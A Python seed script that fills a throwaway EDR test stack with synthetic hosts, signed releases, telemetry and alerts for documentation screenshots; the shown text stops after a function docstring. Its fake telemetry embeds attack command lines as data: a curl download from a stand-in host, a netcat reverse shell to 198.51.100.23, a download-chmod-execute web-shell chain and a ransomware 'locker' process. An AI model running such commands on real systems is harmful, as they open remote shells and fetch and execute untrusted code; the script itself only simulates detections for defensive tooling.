# ruff: noqa: S104, S108 - synthetic data: paths and addresses are text the console shows, nothing is opened or bound
"""Synthetic data for the documentation screenshots (docs/docs-screenshots.md). NOT a test.

Run by ``e2e/run.sh docs-screenshots DIR`` against the throwaway e2e stack. Every value is fictitious: the company
``suaempresa``, hosts ``web-01``, ``db-01``..., users ``ana``/``deploy``/``bruno``, internal addresses in 10.0.0.0/8,
"attacker" addresses in the documentation range 198.51.100.0/24 and domains under example.net/example.org, a license
issued by a key generated here (the stack trusts it only through ``$WORK/extra.env``) and agent releases signed by
another throwaway key with stand-in files. Nothing here reaches SEGARK or a real host.

    keys   generate the throwaway license and release keys; their PUBLIC halves go to $WORK/extra.env (run.sh
           appends it to the stack's .env), the private ones stay in $WORK (mode 0600)
    seed   populate the stack through its public interfaces only: the console API (as admin@suaempresa, with MFA)
           and the agent port (synthetic clients speaking the agent contract, like e2e/smoke.py); writes
           $WORK/docs-state.json (the console credentials and the ids the capture script needs; mode 0600)
    agent  the stand-in agent while the console is captured: keeps the devices online, answers Live Discover
           (LiveQuery) with canned rows and Live Response (LiveTerminal) with a canned shell through the relay

usage: python e2e/docs_seed.py {keys|seed|agent} --work DIR [--console URL --agent URL]
"""

import argparse
import hashlib
import io
import json
import os
import ssl
import sys
import tarfile
import time
import uuid
import zlib
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import httpx
import jwt
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey

sys.path.insert(0, str(Path(__file__).resolve().parent))
from scenario import Console, new_password

LICENSE_KID = "docs-screenshots"
TENANT = "suaempresa"
ADMIN = f"admin@{TENANT}"
BOOT = "5e9a1c27"  # the synthetic sensor boot id (process GUIDs are <boot>:<pid>:<start>)


def _private(path: Path, data: bytes) -> None:
    path.write_bytes(data)
    os.chmod(path, 0o600)


# ------------------------------------------------------------------------------------------------------------ keys


def keys(work: Path) -> None:
    lic = Ed25519PrivateKey.generate()
    rel = Ed25519PrivateKey.generate()
    _private(
        work / "docs-license.key",
        lic.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption()),
    )
    _private(work / "docs-release.key", rel.private_bytes_raw())
    pem = lic.public_key().public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo)
    rel_pub = rel.public_key().public_bytes_raw().hex()
    lines = [
        # Single quotes: Compose keeps the JSON escapes, the settings decode them.
        "OPENEDR_LICENSE_PUBLIC_KEYS='" + json.dumps({LICENSE_KID: pem.decode()}) + "'",
        f'OPENEDR_AGENT_RELEASE_PUBLIC_KEYS=["{rel_pub}"]',
    ]
    _private(work / "extra.env", ("\n".join(lines) + "\n").encode())
    print("docs keys: throwaway license and release keys written (private halves stay in the work dir)")


# ------------------------------------------------------------------------------------------------------------ seed

# The fleet of the screenshots: name, address, OS, kernel, arch, agent version, server or not, ring.
HOSTS = [
    ("web-01", "10.0.1.11", "Ubuntu 24.04.1 LTS", "6.8.0-48-generic", "x86_64", "3.5.0", True, "geral"),
    ("web-02", "10.0.1.12", "Ubuntu 24.04.1 LTS", "6.8.0-48-generic", "x86_64", "3.5.0", True, "geral"),
    (
        "app-01",
        "10.0.1.31",
        "Rocky Linux 9.4 (Blue Onyx)",
        "5.14.0-427.13.1.el9_4.x86_64",
        "x86_64",
        "3.5.0",
        True,
        "geral",
    ),
    ("db-01", "10.0.2.21", "Debian GNU/Linux 12 (bookworm)", "6.1.0-26-amd64", "x86_64", "3.4.2", True, "criticos"),
    ("files-01", "10.0.3.41", "Ubuntu 22.04.5 LTS", "5.15.0-125-generic", "x86_64", "3.4.2", True, "criticos"),
    ("bastion-01", "10.0.0.5", "Debian GNU/Linux 12 (bookworm)", "6.1.0-26-amd64", "x86_64", "3.5.0", True, "geral"),
    ("homolog-01", "10.0.9.11", "Ubuntu 24.04.1 LTS", "6.8.0-48-generic", "x86_64", "3.6.0", True, "piloto"),
    ("homolog-02", "10.0.9.12", "Ubuntu 24.04.1 LTS", "6.8.0-48-generic", "aarch64", "3.6.0", True, "piloto"),
]
RELEASES = ["3.4.2", "3.5.0", "3.6.0"]
KINDS = (
    "sensor_rules,telemetry_pack,isolation_exceptions,allowlists,feature_flags,data_collection,antimalware,"
    "ransomguard,behavior"
)
SHADOW_PACK = "builtin:7c41d2e09a3f"


def license_token(work: Path, installation: dict[str, Any]) -> str:
    """A v2 EDR license for this installation, signed by the throwaway issuer key of ``keys``."""
    sk = serialization.load_pem_private_key((work / "docs-license.key").read_bytes(), password=None)
    now = int(time.time())
    claims = {
        "ver": 2,
        "iss": "segark-billing",
        "aud": "segark-edr",
        "product": "edr",
        "sub": "Sua Empresa",
        "jti": str(uuid.uuid4()),
        "plan": "edr_business",
        "seats": 100,
        "grace_days": 15,
        "rev": 1,
        "features": ["linux_agent", "av_content"],
        "iat": now - 3600,
        "nbf": now - 3600,
        "exp": now + 365 * 86400,
        "inst": installation["install_id"],
        "inst_key": installation["fingerprint"],
    }
    return jwt.encode(claims, sk, algorithm="EdDSA", headers={"kid": LICENSE_KID, "typ": "segark-license+jwt"})


def release_payload(sk: Ed25519PrivateKey, version: str, arch: str) -> bytes:
    """An agent payload in the format of the agent's release/sign.sh, with stand-in binaries (never installed)."""
    files = {
        "bin/sensor-installer": (b"#!/bin/sh\necho 'docs-screenshots stand-in: not an agent'\nexit 1\n", 0o755),
        "bin/sensor-agentd": (f"stand-in sensor-agentd {version} {arch}\n".encode(), 0o755),
        "systemd/sensor-agentd.service": (b"[Unit]\nDescription=agentd\n", 0o644),
        "share/flags-default.json": (b"{}\n", 0o644),
        "etc/rules.yaml": (b"# stand-in\nrules: []\n", 0o644),
        "etc-av/av-engine.json": (b'{"max_scan_mb": 64}\n', 0o644),
        "etc-av/av-content-keys.json": (b'{"keys": [], "revoked_key_ids": []}\n', 0o644),
    }
    entries = []
    for rel, (data, mode) in sorted(files.items()):
        entry: dict[str, Any] = {
            "path": rel,
            "sha256": hashlib.sha256(data).hexdigest(),
            "mode": mode,
            "size": len(data),
        }
        if rel.startswith("bin/"):
            entry["arch"] = arch
        entries.append(entry)
    manifest = (json.dumps({"version": version, "files": entries}, indent=2, sort_keys=True) + "\n").encode()
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        members = [("manifest.json", manifest, 0o644), ("manifest.sig", sk.sign(manifest), 0o644)]
        members += [(rel, data, mode) for rel, (data, mode) in sorted(files.items())]
        for name, data, mode in members:
            info = tarfile.TarInfo(name)
            info.size, info.mode, info.mtime = len(data), mode, int(time.time())
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def ok(r: httpx.Response, what: str) -> Any:
    if r.status_code >= 400:
        raise RuntimeError(f"{what}: HTTP {r.status_code} {r.text[:400]}")
    return r.json() if r.content else None


def status_xml(dev: dict[str, Any], host: tuple, extra: str = "", rev: str = "") -> str:
    name, ip, os_name, kernel, arch, version, server, ring = host
    now = datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")
    ts = int(time.time())
    return (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<cs:computerStatus xmlns:cs="urn:agent-sensor:mcs:computerstatus:1">'
        f'<meta timestamp="{now}" softwareVersion="{version}"/>'
        f"<computerName>{name}</computerName><isServer>{'true' if server else 'false'}</isServer>"
        f"<operatingSystem>{os_name}</operatingSystem><kernelVersion>{kernel}</kernelVersion>"
        f"<processorArchitecture>{arch}</processorArchitecture><deviceId>{dev['device_id']}</deviceId>"
        f"<tenantId>{dev['tenant_id']}</tenantId><ipAddresses><ip>{ip}</ip></ipAddresses>"
        "<macAddresses><mac>02:42:0a:00:01:0b</mac></macAddresses>"
        "<products><product>sensor-agentd</product><product>sensor-ebpf</product></products>"
        '<sensorHealth state="connected" programsLoaded="179" programsAttached="159" lostSamples="0" '
        'decodeErrors="0" rulesLoaded="133" uptimeSeconds="86400" alertsReceived="4" alertsPendingInJournal="0" '
        'exportDropped="0"/>'
        f'<policy revApplied="{rev}" revAvailable="{rev}" lastCheck="{ts}" hasError="false" chunksDownloaded="2" '
        f'bytesSaved="0" rollbacks="0" chunkKinds="{KINDS}" behaviorPolicyVersions="1,2,3" ransomguardSafe="2"/>'
        f'<update agentVersion="{version}" pendingVersion="" contentSequence="0" content="" lastCheck="{ts}" '
        f'lastResult="no_change" lastError="" lastErrorAt="0" lastSuccess="{ts}" failStreak="0" '
        f'installFailStreak="0" productMode="auto" productDeferred="" updateNow="" ring="{ring}" updatingSchema="2"/>'
        '<datafeed enabled="true" dailyLimitBytes="524288000" telemetryLimitBytes="471859200" usedBytes="69701" '
        'dailyDataLimitExceeded="false" pendingBatches="0" bufferedRows="0" droppedRows="0"/>'
        f"{extra}</cs:computerStatus>"
    )


BEHAVIOR_STATUS = (
    'mode="shadow" policyMode="shadow" policyRev="rev-3" policySeq="3" policyRefused="0" pack="{pack}" '
    'rulesLoaded="24" rulesDisabled="0" rulesDisabledUnknown="0" eventsOffered="1843202" eventsDroppedQueue="0" '
    'eventsEvaluated="1843202" eventsLate="3" eventsWithoutIdentity="12" observations="{obs}" observationsDropped="0" '
    'detectionsSuppressed="0" statesLive="311" statesEvicted="0" partialsEvicted="0" treeEvicted="0" '
    'bytesInUse="139022" memoryBudgetBytes="67108864" engineFailures="0" slowEvents="0" maxEventMicros="41" '
    'eventsLateAccepted="0" clockSource="monotonic" rulesOmitted="0" sources="process_exec,file,network" '
    'sourcesMissing="" execIdentityKernel="10" execIdentityProc="0" execIdentityNone="0" '
    'policyVersion="3" rulesAlert="1" rulesOverrideStale="0" alerts="1" alertsDropped="0" '
    'packSource="channel" packSequence="7" packSwaps="1" packRefused="0" packFallbacks="0" packError="" '
    'partialsDroppedSwap="0" '
    'responseLatch="off" responseDryRun="true" responseBreaker="closed" responseMaxPerMin="5" '
    'responseRulesPermitted="0" responseProposed="0" responseRefused="0" responseRefusedBy="" '
    'responseDryRunActions="0" responseExecuted="0" responseBreakerTrips="0" '
    'sourceEventsFiltered="0" sourceEventsDropped="0"'
)


class Agent:
    """A synthetic client of the agent port (like e2e/smoke.py): the agent contract, no agent."""

    def __init__(self, url: str, ca: Path, dev: dict[str, Any], host: tuple) -> None:
        self.http = httpx.Client(base_url=url, verify=str(ca), timeout=30)
        self.dev, self.host = dev, host
        self.batch = int(time.time() * 1000) % 1_000_000_000

    @property
    def bearer(self) -> dict[str, str]:
        return {"Authorization": f"Bearer {self.dev['session_bearer']}"}

    def status(self, extra: str = "") -> None:
        # Report the signed policy as applied (the stand-in neither verifies nor enforces it).
        r = self.http.get(f"/devices/{self.dev['device_id']}/policy", headers=self.bearer)
        rev = r.headers.get("etag", "").strip('"') if r.status_code == 200 else ""
        xml = status_xml(self.dev, self.host, extra, rev)
        ok(self.http.post(f"/devices/{self.dev['device_id']}/status", headers=self.bearer, content=xml), "status")

    def feed(self, items: list[dict[str, Any]]) -> None:
        self.batch += 1
        raw = json.dumps({"batchId": self.batch, "items": items}).encode()
        r = self.http.post(
            f"/devices/{self.dev['device_id']}/feeds/scheduled_query",
            content=zlib.compress(raw),
            headers={
                **self.bearer,
                "Content-Type": "application/json",
                "Content-Encoding": "deflate",
                "X-Device-Id": self.dev["device_id"],
                "X-Tenant-Id": self.dev["tenant_id"],
                "X-Batch-Id": str(self.batch),
                "X-Uncompressed-Length": str(len(raw)),
            },
        )
        if r.status_code != 202:
            raise RuntimeError(f"feed {self.host[0]}: HTTP {r.status_code} {r.text[:300]}")

    def poll(self, apps: str = "CORE;LiveQuery;LiveTerminal") -> list[dict[str, Any]]:
        r = self.http.get(f"/devices/{self.dev['device_id']}/commands/applications/{apps}", headers=self.bearer)
        return r.json().get("commands", []) if r.status_code == 200 else []

    def ack(self, command_id: str, status: str | None = None) -> None:
        body = {} if status is None else {"status": status}
        self.http.post(f"/devices/{self.dev['device_id']}/commands/{command_id}/ack", headers=self.bearer, json=body)


def setup_platform(admin: Console, work: Path) -> dict[str, Any]:
    """License, agent releases (x86_64 and aarch64) and the update rings."""
    installation = ok(admin.get("/api/license"), "license")["installation"]
    ok(admin.put("/api/license", {"token": license_token(work, installation)}), "import license")
    sk = Ed25519PrivateKey.from_private_bytes((work / "docs-release.key").read_bytes())
    ids: dict[tuple[str, str], str] = {}
    for version in RELEASES:
        for arch in ("x86_64", "aarch64"):
            r = admin.http.post(
                "/api/agent-releases",
                headers=admin._h(),
                files={"file": (f"sensor-agent-{version}-{arch}.tar.gz", release_payload(sk, version, arch))},
            )
            ids[(version, arch)] = ok(r, f"upload release {version} {arch}")["id"]
    rings = [
        ("piloto", 48, "Servidores de homologação: recebem a versão nova primeiro"),
        ("geral", 72, "Servidores de aplicação e web"),
        ("criticos", 168, "Banco de dados e arquivos: só depois do anel geral"),
    ]
    for position, (name, soak, description) in enumerate(rings):
        body = {"name": name, "position": position, "soak_hours": soak, "description": description}
        r = admin.post("/api/updates/rings", body)
        if r.status_code != 409:
            ok(r, f"ring {name}")
    for ring, version in (("piloto", "3.6.0"), ("geral", "3.5.0"), ("criticos", "3.4.2")):
        for arch in ("x86_64", "aarch64"):
            body = {"release_id": ids[(version, arch)]}
            ok(admin.put(f"/api/updates/rings/{ring}/{arch}/pin", body), f"pin {ring} {arch}")
    return {"releases": {f"{v}/{a}": i for (v, a), i in ids.items()}}


def enroll_fleet(admin: Console, args: argparse.Namespace) -> dict[str, Agent]:
    token = ok(admin.post("/api/enrollment-tokens", {"name": "Servidores Linux", "expires_in_days": 30}), "token")
    agents: dict[str, Agent] = {}
    ca = args.work / "pki" / "ca.crt"
    for host in HOSTS:
        name, _ip, os_name, _kernel, arch, version, server, _ring = host
        body = {
            "registration_token": token["token"],
            "hostname": name,
            "agent_version": version,
            "arch": arch,
            "machine_id": hashlib.sha256(name.encode()).hexdigest()[:32],
            "os": "linux",
            "os_version": os_name,
            "is_server": server,
        }
        for _ in range(30):  # the gateway re-reads the license just imported within a few seconds
            r = httpx.post(f"{args.agent}/enroll", verify=str(ca), timeout=30, json=body)
            if r.status_code != 409:
                break
            time.sleep(2)
        agents[name] = Agent(args.agent, ca, ok(r, f"enroll {name}"), host)
    for a in agents.values():
        a.status(f"<behavior {BEHAVIOR_STATUS.format(pack=SHADOW_PACK, obs=7)}/>")
        a.poll()
    return agents


# ------------------------------------------------------------------------------------------- telemetry and alerts


def row(feed: str, ts: int, **columns: Any) -> dict[str, Any]:
    return {"query": feed, "timestamp": ts, "columns": {k: str(v) for k, v in columns.items()}}


def guid(pid: int, start: int) -> str:
    return f"{BOOT}:{pid}:{start}"


def proc(ts: int, pid: int, parent: int, path: str, cmdline: str, uid: int, start: int, pstart: int) -> dict[str, Any]:
    return row(
        "process_events",
        ts,
        pid=pid,
        path=path,
        mode="execve",
        cmdline=cmdline,
        uid=uid,
        parent=parent,
        time=ts,
        eid=f"{BOOT}:{pid}:{start}",
        syscall="execve",
        process_guid=guid(pid, start),
        parent_guid=guid(parent, pstart) if pstart else "",
    )


def net(ts: int, pid: int, exe: str, remote: str, port: int, uid: int = 0, sni: str = "") -> dict[str, Any]:
    return row(
        "network_connections",
        ts,
        time=ts,
        pid=pid,
        uid=uid,
        executable=exe,
        direction="out",
        protocol="tcp",
        remote_address=remote,
        remote_port=port,
        local_port=51234,
        sni=sni,
        count=1,
        bytes_sent=1200,
        bytes_received=48000,
        container_id="",
        eid=f"{BOOT}:n{pid}:{ts}",
    )


def dns(ts: int, pid: int, exe: str, query: str, uid: int = 0) -> dict[str, Any]:
    return row(
        "dns_events",
        ts,
        time=ts,
        pid=pid,
        uid=uid,
        executable=exe,
        query=query,
        query_type="A",
        resolver="10.0.0.53",
        eid=f"{BOOT}:d{pid}:{ts}",
    )


def fevent(ts: int, pid: int, exe: str, action: str, target: str, uid: int = 0) -> dict[str, Any]:
    return row(
        "file_events",
        ts,
        time=ts,
        pid=pid,
        uid=uid,
        executable=exe,
        action=action,
        target_path=target,
        dest_path="",
        count=1,
        container_id="",
        eid=f"{BOOT}:f{pid}:{ts}",
    )


def iso_ns(ts: float) -> str:
    ms = round(ts * 1000)
    return datetime.fromtimestamp(ms // 1000, UTC).strftime("%Y-%m-%dT%H:%M:%S") + f".{ms % 1000:03d}000000Z"


def lineage(*nodes: tuple[int, int, int, str, str, str]) -> str:
    """[0] = the process, then its ancestors: (pid, start, ppid, exe, cmdline, user)."""
    return json.dumps(
        [
            {"guid": guid(pid, start), "pid": pid, "ppid": ppid, "exe": exe, "cmdline": cmd, "user": user}
            for pid, start, ppid, exe, cmd, user in nodes
        ]
    )


def reverse_shell(a: Agent, t0: int) -> None:
    """web-01: an SSH session downloads a script that opens a reverse shell (a rule detection, not behavioural)."""
    cmd_curl = "curl -fsSL http://updates.example.net/upd.sh -o /tmp/.upd.sh"
    rows = [
        proc(t0 - 7200, 812, 1, "/usr/sbin/sshd", "sshd: deploy [priv]", 0, 1000, 0),
        proc(t0 - 95, 23410, 812, "/usr/bin/bash", "-bash", 1001, 5100, 1000),
        proc(t0 - 40, 23458, 23410, "/usr/bin/curl", cmd_curl, 1001, 5160, 5100),
        dns(t0 - 40, 23458, "/usr/bin/curl", "updates.example.net", 1001),
        net(t0 - 39, 23458, "/usr/bin/curl", "198.51.100.23", 80, 1001),
        fevent(t0 - 38, 23458, "/usr/bin/curl", "write", "/tmp/.upd.sh", 1001),
        proc(t0 - 20, 23461, 23410, "/usr/bin/sh", "sh /tmp/.upd.sh", 1001, 5180, 5100),
        proc(t0 - 2, 23467, 23461, "/usr/bin/nc", "nc 198.51.100.23 4444 -e /bin/sh", 1001, 5200, 5180),
        net(t0 - 1, 23467, "/usr/bin/nc", "198.51.100.23", 4444, 1001),
    ]
    det = row(
        "detections",
        t0,
        alert_id=f"{BOOT}-41",
        schema=1,
        policy_id="OEDR-LNX-0031",
        name="Shell reversa com netcat",
        severity="high",
        mitre="T1059.004,T1095",
        mitre_primary="T1059.004",
        pid=23467,
        ppid=23461,
        uid=1001,
        user="deploy",
        exe="/usr/bin/nc",
        parent_exe="/usr/bin/sh",
        cmdline="nc 198.51.100.23 4444 -e /bin/sh",
        container_id="",
        event_ts=t0,
        received_ts=t0,
        details="reverse shell | exec /usr/bin/nc -e /bin/sh",
        subject="",
        actions="alert",
        sensor_boot_id=BOOT,
        sensor_seq=41,
        alert_group_id="",
        incident_id="",
        batch_id="",
        batched_before="",
        sha256="",
        image_name="",
        container_name="",
        pod_name="",
        namespace="",
        threat_source="rules",
        rule_id="OEDR-LNX-0031",
        process_guid=guid(23467, 5200),
        parent_guid=guid(23461, 5180),
        euser="deploy",
        login_user="deploy",
        tty="pts/1",
        session_id="4",
        target_kind="network",
        target_path="",
        target_address="198.51.100.23",
        target_port=4444,
        context_source="engine",
        lineage=lineage(
            (23467, 5200, 23461, "/usr/bin/nc", "nc 198.51.100.23 4444 -e /bin/sh", "deploy"),
            (23461, 5180, 23410, "/usr/bin/sh", "sh /tmp/.upd.sh", "deploy"),
            (23410, 5100, 812, "/usr/bin/bash", "-bash", "deploy"),
            (812, 1000, 1, "/usr/sbin/sshd", "sshd: deploy [priv]", "root"),
        ),
    )
    a.feed([*rows, det])


L2_RULE = ("OEDR-BHV-0002", 2, "Arquivo baixado e executado")


def behavior_chain(t: float, pids: dict[str, tuple[int, int]], parent: tuple[int, int]) -> str:
    steps = [
        ("download", "file_write", "curl", {"image": "/usr/bin/curl", "path": "/tmp/kworkerd"}),
        ("chmod", "file_chmod", "chmod", {"image": "/usr/bin/chmod", "path": "/tmp/kworkerd", "mode": "755"}),
        ("exec", "process_start", "kworkerd", {"image": "/tmp/kworkerd", "cmdline": "/tmp/kworkerd -c ***"}),
    ]
    out = []
    for n, (step, kind, who, evidence) in enumerate(steps, start=1):
        pid, start = pids[who]
        out.append(
            {
                "n": n,
                "step": step,
                "kind": kind,
                "seq": 81230 + n * 7,
                "ts": iso_ns(t + 0.2 * n),
                "process_guid": guid(pid, start),
                "parent_guid": guid(*parent),
                "pid": pid,
                "count": 1,
                "evidence": evidence,
            }
        )
    return json.dumps({"v": 1, "truncated": False, "steps_total": len(out), "steps": out}, separators=(",", ":"))


def observation(
    ts: int,
    event_id: str,
    rule: tuple[str, int, str],
    pid: int,
    start: int,
    path: str,
    confidence: str = "medium",
    chain: str = "",
) -> dict[str, Any]:
    rule_id, version, title = rule
    return row(
        "av_events",
        ts,
        event_id=event_id,
        schema=1,
        kind="behavior_observation",
        correlation_id="",
        quarantine_id="",
        threat_name=rule_id,
        threat_type="",
        path=path,
        sha256="",
        succeeded="true",
        result="observed",
        trigger="behavioral",
        event_ts=ts,
        received_ts=ts,
        sensor_boot_id=BOOT,
        sensor_seq=event_id.rsplit("-", 1)[-1],
        threat_source="behavioral",
        rule_id=rule_id,
        rule_version=version,
        rule_title=title,
        severity="medium",
        confidence=confidence,
        mitre="T1053.003",
        mitre_primary="T1053.003",
        mitre_tactics="TA0003",
        detection_id=f"bhv-{hashlib.sha256(event_id.encode()).hexdigest()[:16]}",
        mode="shadow",
        action="observed",
        blocked="false",
        behavior_scope="host",
        behavior_first_ts=iso_ns(ts - 1),
        behavior_last_ts=iso_ns(ts),
        behavior_pack=SHADOW_PACK,
        behavior_chain=chain,
        process_guid=guid(pid, start),
        context_source="engine",
    )


SHADOW_RULES = {
    "0005": ("OEDR-BHV-0005", 1, "Tarefa agendada criada por processo web"),
    "0007": ("OEDR-BHV-0007", 3, "Binário em /tmp com conexão de saída"),
    "0011": ("OEDR-BHV-0011", 1, "Script de backup apaga muitos arquivos"),
}


def behavioral_l2(a: Agent, t0: int) -> None:
    """app-01: a web shell under php-fpm downloads, marks executable and runs a binary: the L2 rule in alert mode
    (with its chain) plus a shadow observation of another rule on the same process."""
    pids = {
        "php": (1650, 300),
        "sh": (4100, 9000),
        "curl": (4242, 9012),
        "chmod": (4243, 9020),
        "kworkerd": (4244, 9031),
    }
    cmd = "sh -c curl -s http://pool.example.org/k -o /tmp/kworkerd && chmod 755 /tmp/kworkerd && /tmp/kworkerd -c ***"
    rows = [
        proc(t0 - 86400, 1650, 1, "/usr/sbin/php-fpm", "php-fpm: pool www", 48, 300, 0),
        proc(t0 - 3, 4100, 1650, "/usr/bin/sh", cmd, 48, 9000, 300),
        proc(t0 - 2, 4242, 4100, "/usr/bin/curl", "curl -s http://pool.example.org/k -o /tmp/kworkerd", 48, 9012, 9000),
        dns(t0 - 2, 4242, "/usr/bin/curl", "pool.example.org", 48),
        net(t0 - 2, 4242, "/usr/bin/curl", "198.51.100.77", 80, 48),
        fevent(t0 - 2, 4242, "/usr/bin/curl", "write", "/tmp/kworkerd", 48),
        proc(t0 - 1, 4243, 4100, "/usr/bin/chmod", "chmod 755 /tmp/kworkerd", 48, 9020, 9000),
        proc(t0, 4244, 4100, "/tmp/kworkerd", "/tmp/kworkerd -c ***", 48, 9031, 9000),
        net(t0 + 1, 4244, "/tmp/kworkerd", "198.51.100.77", 443, 48),
        dns(t0 + 1, 4244, "/tmp/kworkerd", "pool.example.org", 48),
    ]
    chain = behavior_chain(t0 - 1.5, pids, pids["sh"])
    rule_id, version, title = L2_RULE
    det = row(
        "detections",
        t0 + 1,
        alert_id=f"{BOOT}-77",
        schema=1,
        policy_id=rule_id,
        name=title,
        severity="high",
        mitre="T1105,T1222.002",
        mitre_primary="T1105",
        mitre_tactics="TA0011,TA0005",
        pid=4244,
        ppid=4100,
        uid=48,
        user="apache",
        exe="/tmp/kworkerd",
        parent_exe="/usr/bin/sh",
        cmdline="/tmp/kworkerd -c ***",
        container_id="",
        event_ts=t0 + 1,
        received_ts=t0 + 1,
        details="",
        subject="",
        actions="alert",
        sensor_boot_id=BOOT,
        sensor_seq=77,
        alert_group_id="",
        incident_id="",
        batch_id="",
        batched_before="",
        sha256="",
        threat_source="behavioral",
        rule_id=rule_id,
        rule_version=version,
        rule_title=title,
        confidence="high",
        detection_id="bhv-7c41d2e09a3f0077",
        mode="alert",
        behavior_scope="host",
        behavior_pack=SHADOW_PACK,
        behavior_first_ts=iso_ns(t0 - 1.3),
        behavior_last_ts=iso_ns(t0 - 0.9),
        behavior_chain=chain,
        process_guid=guid(4244, 9031),
        parent_guid=guid(4100, 9000),
        euser="apache",
        login_user="",
        context_source="engine",
        lineage=lineage(
            (4244, 9031, 4100, "/tmp/kworkerd", "/tmp/kworkerd -c ***", "apache"),
            (4100, 9000, 1650, "/usr/bin/sh", cmd, "apache"),
            (1650, 300, 1, "/usr/sbin/php-fpm", "php-fpm: pool www", "apache"),
        ),
    )
    obs = observation(t0 + 2, f"{BOOT}-obs-90", SHADOW_RULES["0007"], 4244, 9031, "/tmp/kworkerd", "medium")
    a.feed([*rows, det, obs])


def shadow_observations(agents: dict[str, Agent], t0: int) -> None:
    """Shadow observations (never alerts) of the rules the promotion screen measures."""
    for i, (host, rule, path) in enumerate(
        [
            ("web-02", "0005", "/usr/bin/crontab"),
            ("web-02", "0005", "/usr/bin/crontab"),
            ("bastion-01", "0011", "/usr/local/bin/backup.sh"),
            ("db-01", "0011", "/usr/local/bin/backup.sh"),
            ("db-01", "0011", "/usr/local/bin/backup.sh"),
            ("app-01", "0005", "/usr/bin/crontab"),
        ]
    ):
        ts = t0 - 3600 * (i + 2)
        agents[host].feed([observation(ts, f"{BOOT}-obs-{i + 10}", SHADOW_RULES[rule], 3000 + i, 7000 + i, path)])


def ransomware(a: Agent, t0: int) -> None:
    """files-01: a process encrypts the shared folder; the agent contains it and rolls the files back."""
    lin = lineage(
        (7311, 8800, 7290, "/home/ana/.cache/upd/locker", "locker --encrypt /srv/arquivos", "ana"),
        (7290, 8700, 1, "/usr/bin/bash", "bash", "ana"),
    )
    common = dict(
        schema=1,
        correlation_id="",
        quarantine_id="",
        threat_name="OpenEDR.Ransom.Randomized",
        threat_type="ransomware",
        path="/srv/arquivos/financeiro/orcamento-2027.xlsx",
        sha256="",
        trigger="ransomguard",
        sensor_boot_id=BOOT,
        rg_detection_id=4,
        rg_group="00000000000002bc",
        rg_mode="block",
        rg_algorithms="randomized,note",
        rg_processes="7311:8800:/home/ana/.cache/upd/locker",
        rg_files="/srv/arquivos/financeiro/orcamento-2027.xlsx\n/srv/arquivos/financeiro/folha-novembro.xlsx\n"
        "/srv/arquivos/comercial/propostas.docx\n/srv/arquivos/LEIA-ME.txt",
        rg_files_total=37,
        rg_remote_clients="",
        rg_reason="37 arquivos cifrados em 41 s e 2 arquivos-isca alterados",
        process_guid=guid(7311, 8800),
        parent_guid=guid(7290, 8700),
        euser="ana",
        login_user="ana",
        lineage=lin,
        target_kind="file",
        target_path="/srv/arquivos/financeiro/orcamento-2027.xlsx",
        context_source="engine",
    )
    detected = row(
        "av_events",
        t0,
        event_id=f"{BOOT}-rg-1",
        kind="ransomware_detected",
        succeeded="true",
        result="contain",
        event_ts=t0,
        received_ts=t0,
        sensor_seq=101,
        pid=7311,
        pid_start_ticks=8800,
        findings="",
        severity="high",
        **common,
    )
    response = row(
        "av_events",
        t0 + 20,
        event_id=f"{BOOT}-rg-2",
        kind="ransomware_response",
        succeeded="true",
        result="done",
        event_ts=t0 + 20,
        received_ts=t0 + 20,
        sensor_seq=102,
        rg_rollback="yes",
        rg_killed=1,
        rg_kill_failed="",
        rg_restored=36,
        rg_removed=1,
        rg_conflicts=0,
        rg_unrecoverable=1,
        rg_restore_failed=0,
        rg_rollback_steps="restore\t/srv/arquivos/financeiro/orcamento-2027.xlsx\tdone\n"
        "delete_created\t/srv/arquivos/LEIA-ME.txt\tdone",
        rg_warnings="video-institucional.mp4 sem cópia (maior que o teto)",
        rg_blocked_ips="",
        rg_block_failed="",
        rg_sessions_dropped=0,
        **common,
    )
    a.feed([detected, response])


def other_alerts(agents: dict[str, Agent], t0: int) -> None:
    """A quarantined test file and a credential-access rule, so the list is not one alert long."""
    agents["web-02"].feed(
        [
            row(
                "av_events",
                t0 - 5400,
                event_id=f"{BOOT}-av-3",
                schema=1,
                kind="clean",
                correlation_id="oa-3",
                quarantine_id="q-3",
                threat_name="EICAR-Test-File",
                threat_type="test",
                path="/var/www/uploads/eicar.com",
                sha256="275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
                succeeded="true",
                result="quarantined",
                trigger="on_access",
                event_ts=t0 - 5400,
                received_ts=t0 - 5400,
                sensor_boot_id=BOOT,
                sensor_seq=3,
                pid="",
                pid_start_ticks="",
                findings="",
                severity="",
            )
        ]
    )
    agents["db-01"].feed(
        [
            row(
                "detections",
                t0 - 9000,
                alert_id=f"{BOOT}-12",
                schema=1,
                policy_id="OEDR-LNX-0012",
                name="Leitura de /etc/shadow por processo inesperado",
                severity="medium",
                mitre="T1003.008",
                mitre_primary="T1003.008",
                pid=30112,
                ppid=30100,
                uid=0,
                user="root",
                exe="/usr/bin/python3",
                parent_exe="/usr/bin/bash",
                cmdline="python3 /opt/scripts/inventario.py",
                container_id="",
                event_ts=t0 - 9000,
                received_ts=t0 - 9000,
                details="open /etc/shadow",
                subject="/etc/shadow",
                actions="alert",
                sensor_boot_id=BOOT,
                sensor_seq=12,
                alert_group_id="",
                incident_id="",
                batch_id="",
                batched_before="",
                sha256="",
                threat_source="rules",
                rule_id="OEDR-LNX-0012",
            )
        ]
    )


# ------------------------------------------------------------------------------------------------------- policies


def publish(admin: Console, policy_id: str, content: dict[str, Any], note: str) -> int:
    created = ok(admin.post(f"/api/policies/{policy_id}/versions", {"content": content, "note": note}), note)
    number = created["version"]
    ok(admin.post(f"/api/policies/{policy_id}/versions/{number}/publish"), f"publish {note}")
    return int(number)


def seed_policies(admin: Console) -> dict[str, str]:
    """The behavioural engine in shadow on the servers, with the L2 rule already promoted to alert; a pilot policy
    for the homologation servers with a weaker choice, so the form shows both badges."""
